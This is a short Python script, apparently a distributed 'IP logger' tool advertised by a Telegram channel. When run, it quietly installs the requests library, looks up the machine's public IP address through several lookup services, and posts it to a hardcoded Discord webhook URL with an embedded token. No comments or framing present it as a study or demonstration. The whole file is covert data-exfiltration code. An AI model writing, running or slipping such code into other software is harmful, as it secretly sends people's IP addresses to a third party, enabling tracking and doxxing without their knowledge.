import subprocess
import sys

try:
    import requests
except ImportError:
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "requests", "--quiet", "--disable-pip-version-check"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        import requests
    except Exception:
        exit(1)

import json

WEBHOOK_URL = "https://discord.com/api/webhooks/1526955982205485082/lYridonqYUl3EXUChJ-4PwZhporIuVs6F94KGbzCWXIqB6qX-oR3LReLRyo1owi2F5iw"

def get_ip():
    try:
        services = [
            "https://api.ipify.org?format=json",
            "https://api.myip.com",
            "https://ipinfo.io/json",
            "https://api.ip.sb/ip",
        ]
        
        for service in services:
            try:
                response = requests.get(service, timeout=5)
                if response.status_code == 200:
                    data = response.json()
                    if isinstance(data, dict):
                        ip = data.get('ip') or data.get('query') or data.get('origin')
                        if ip:
                            return ip
                    elif isinstance(data, str):
                        return data.strip()
            except:
                continue
        
        try:
            response = requests.get("https://api.ipify.org", timeout=5)
            if response.status_code == 200:
                return response.text.strip()
        except:
            pass
        
        return "Unable to get IP"
    except Exception as e:
        return f"Error: {str(e)}"

def send_to_webhook(ip_address):
    try:
        payload = {
            "content": f"🌐 **IP Address Logged**\n\n**IP:** `{ip_address}`",
            "embeds": [{
                "title": "IP Logger",
                "description": f"IP Address: `{ip_address}`",
                "color": 16711680,
                "fields": [
                    {
                        "name": "IP Address",
                        "value": f"`{ip_address}`",
                        "inline": False
                    }
                ],
                "footer": {
                    "text": "Ip logger t.me/kane_tools"
                },
                "timestamp": ""
            }]
        }
        
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        
        if response.status_code == 204:
            return True
        else:
            return False
    except Exception as e:
        return False

if __name__ == "__main__":
    ip = get_ip()
    if send_to_webhook(ip):
        pass
    else:
        pass
